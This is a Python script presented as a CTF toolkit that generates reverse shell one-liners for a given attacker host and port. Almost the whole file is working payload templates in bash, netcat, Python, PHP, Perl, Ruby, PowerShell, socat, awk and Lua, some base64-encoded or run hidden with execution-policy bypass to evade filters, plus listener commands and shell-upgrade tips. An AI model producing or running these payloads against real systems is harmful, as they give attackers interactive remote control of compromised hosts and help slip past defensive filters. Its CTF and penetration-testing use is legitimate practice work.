#!/usr/bin/env python3
"""
reverse_shell_gen.py - Reverse shell one-liner generator for CTFs
Author: Sebastian294
"""

import argparse
import base64
import sys

BANNER = r"""
=================================================
    Reverse Shell Generator — by Sebastian294
=================================================
"""

# Each shell: (name, description, template_fn)
# {LHOST} and {LPORT} are substituted; {B64} for base64 payloads
SHELLS = {}


def reg(name, desc):
    def decorator(fn):
        SHELLS[name] = {"desc": desc, "fn": fn}
        return fn

    return decorator


@reg("bash-tcp", "Bash /dev/tcp redirect")
def bash_tcp(host, port):
    return f"bash -i >& /dev/tcp/{host}/{port} 0>&1"


@reg("bash-196", "Bash using fd 196")
def bash_196(host, port):
    return f"0<&196;exec 196<>/dev/tcp/{host}/{port}; sh <&196 >&196 2>&196"


@reg("bash-udp", "Bash /dev/udp redirect")
def bash_udp(host, port):
    return f"sh -i >& /dev/udp/{host}/{port} 0>&1"


@reg("python3", "Python 3 socket reverse shell")
def python3_shell(host, port):
    return (
        f"python3 -c 'import socket,subprocess,os;"
        f's=socket.socket();s.connect(("{host}",{port}));'
        f"os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
        f'subprocess.call(["/bin/sh","-i"])\''
    )


@reg("python2", "Python 2 socket reverse shell")
def python2_shell(host, port):
    return (
        f"python -c 'import socket,subprocess,os;"
        f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
        f's.connect(("{host}",{port}));'
        f"os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
        f'p=subprocess.call(["/bin/sh","-i"])\''
    )


@reg("python3-b64", "Python 3 base64-encoded (bypass filters)")
def python3_b64(host, port):
    inner = (
        f"import socket,subprocess,os;"
        f's=socket.socket();s.connect(("{host}",{port}));'
        f"os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
        f'subprocess.call(["/bin/sh","-i"])'
    )
    b64 = base64.b64encode(inner.encode()).decode()
    return f"python3 -c \"exec(__import__('base64').b64decode('{b64}').decode())\""


@reg("nc-mkfifo", "Netcat with mkfifo (most compatible)")
def nc_mkfifo(host, port):
    return f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {host} {port} >/tmp/f"


@reg("nc-e", "Netcat with -e flag (older nc versions)")
def nc_e(host, port):
    return f"nc -e /bin/sh {host} {port}"


@reg("nc-openbsd", "Netcat OpenBSD style")
def nc_openbsd(host, port):
    return f"rm -f /tmp/f; mkfifo /tmp/f; nc {host} {port} < /tmp/f | /bin/sh > /tmp/f 2>&1; rm /tmp/f"


@reg("php-exec", "PHP exec() one-liner")
def php_exec(host, port):
    return (
        f'php -r \'$sock=fsockopen("{host}",{port});exec("/bin/sh -i <&3 >&3 2>&3");\''
    )


@reg("php-passthru", "PHP passthru() — useful when exec is disabled")
def php_passthru(host, port):
    inner = f"bash -i >& /dev/tcp/{host}/{port} 0>&1"
    b64 = base64.b64encode(inner.encode()).decode()
    return f"php -r 'passthru(\"echo {b64}|base64 -d|bash\");'"


@reg("php-shell", "PHP /bin/sh via proc_open")
def php_proc(host, port):
    return (
        f'php -r \'$p=proc_open("/bin/sh",[0=>array("pipe","r"),'
        f'1=>array("pipe","w"),2=>array("pipe","w")],$pipes,'
        f'null,null);$s=fsockopen("{host}",{port});'
        f"stream_copy_to_stream($pipes[1],$s);'"
    )


@reg("ruby", "Ruby TCP socket")
def ruby_shell(host, port):
    return (
        f"ruby -rsocket -e 'exit if fork;"
        f'c=TCPSocket.new("{host}","{port}");'
        f'while(cmd=c.gets);IO.popen(cmd,"r"){{|io|c.print io.read}}end\''
    )


@reg("perl", "Perl socket reverse shell")
def perl_shell(host, port):
    return (
        f'perl -e \'use Socket;$i="{host}";$p={port};'
        f'socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));'
        f"connect(S,sockaddr_in($p,inet_aton($i)));"
        f'open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");'
        f'exec("/bin/sh -i");\''
    )


@reg("powershell", "PowerShell TCP (Windows)")
def powershell_shell(host, port):
    inner = (
        f"$client = New-Object System.Net.Sockets.TCPClient('{host}',{port});"
        f"$stream = $client.GetStream();"
        f"[byte[]]$bytes = 0..65535|%{{0}};"
        f"while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{"
        f"$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);"
        f"$sendback = (iex $data 2>&1 | Out-String);"
        f"$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
        f"$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
        f"$stream.Write($sendbyte,0,$sendbyte.Length);"
        f"$stream.Flush()}};"
        f"$client.Close()"
    )
    b64 = base64.b64encode(inner.encode("utf-16-le")).decode()
    return f"powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {b64}"


@reg("powershell-plain", "PowerShell plain (no encoding)")
def powershell_plain(host, port):
    return (
        f"powershell -nop -c \"$client=New-Object Net.Sockets.TCPClient('{host}',{port});"
        f"$stream=$client.GetStream();"
        f"[byte[]]$bytes=0..65535|%{{0}};"
        f"while(($i=$stream.Read($bytes,0,$bytes.Length))-ne 0){{"
        f"$data=(New-Object Text.ASCIIEncoding).GetString($bytes,0,$i);"
        f"$sb=(iex $data 2>&1|Out-String);$sb+='PS '+(pwd).Path+'> ';"
        f"$sb=[text.encoding]::ASCII.GetBytes($sb);"
        f"$stream.Write($sb,0,$sb.Length);$stream.Flush()}};"
        f'$client.Close()"'
    )


@reg("socat", "Socat fully interactive PTY shell")
def socat_shell(host, port):
    return f"socat TCP:{host}:{port} EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane"


@reg("awk", "AWK /inet TCP socket")
def awk_shell(host, port):
    return (
        f'awk \'BEGIN{{s="/inet/tcp/0/{host}/{port}";'
        f'while(42){{do{{printf "shell>" |& s; s |& getline c;'
        f'while((c |& getline) > 0)print $0 |& s;close(c)}}while(c!="exit")}}}}\''
    )


@reg("lua", "Lua socket reverse shell")
def lua_shell(host, port):
    return (
        f"lua -e \"require('socket');"
        f"t=socket.tcp();"
        f"t:connect('{host}','{port}');"
        f"while true do c,e=t:receive();if not c then break end;"
        f"local f=io.popen(c,'r');local d=f:read('*a');f:close();t:send(d) end;t:close()\""
    )


LISTENER_CMDS = {
    "nc": lambda p: f"nc -lvnp {p}",
    "rlwrap": lambda p: f"rlwrap nc -lvnp {p}",
    "socat": lambda p: f"socat file:`tty`,raw,echo=0 tcp-listen:{p},reuseaddr",
    "pwncat": lambda p: f"pwncat-cs -lp {p}",
}

UPGRADE_TIPS = [
    "# Upgrade to fully interactive shell:",
    "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'",
    "# Then: Ctrl+Z  →  stty raw -echo; fg  →  reset",
    "export TERM=xterm; export SHELL=/bin/bash",
]


def list_shells():
    print(BANNER)
    print(f"  {'NAME':<20} DESCRIPTION")
    print("  " + "-" * 55)
    for name, data in SHELLS.items():
        print(f"  {name:<20} {data['desc']}")
    print()


def generate(host: str, port: int, shell_type: str, listener: str):
    print(BANNER)

    if shell_type == "all":
        targets = list(SHELLS.keys())
    elif shell_type not in SHELLS:
        print(f"[-] Unknown shell type: '{shell_type}'")
        print(f"    Available: {', '.join(SHELLS.keys())}")
        sys.exit(1)
    else:
        targets = [shell_type]

    for name in targets:
        cmd = SHELLS[name]["fn"](host, port)
        print(f"[+] {name}  —  {SHELLS[name]['desc']}")
        print(f"    {cmd}\n")

    # Listener
    print("-" * 60)
    print(f"[*] Start your listener on port {port}:\n")
    for lname, lfn in LISTENER_CMDS.items():
        print(f"    [{lname}]  {lfn(port)}")

    print("\n[*] After catching the shell:")
    for tip in UPGRADE_TIPS:
        print(f"    {tip}")
    print()


def main():
    parser = argparse.ArgumentParser(
        description="CTF Toolkit — Reverse Shell Generator",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Examples:\n"
        "  python3 reverse_shell_gen.py 10.10.14.5 4444\n"
        "  python3 reverse_shell_gen.py 10.10.14.5 4444 -s nc-mkfifo\n"
        "  python3 reverse_shell_gen.py 10.10.14.5 4444 -s all\n"
        "  python3 reverse_shell_gen.py 10.10.14.5 4444 -s powershell\n"
        "  python3 reverse_shell_gen.py --list",
    )
    parser.add_argument("host", nargs="?", help="Your LHOST (attacker IP)")
    parser.add_argument("port", nargs="?", type=int, help="Your LPORT")
    parser.add_argument(
        "-s",
        "--shell",
        default="bash-tcp",
        help="Shell type (default: bash-tcp) | use 'all' for every shell",
    )
    parser.add_argument(
        "--list", action="store_true", help="List all available shell types and exit"
    )

    args = parser.parse_args()

    if args.list:
        list_shells()
        sys.exit(0)

    if not args.host or not args.port:
        parser.print_help()
        sys.exit(1)

    generate(args.host, args.port, args.shell, "nc")


if __name__ == "__main__":
    main()
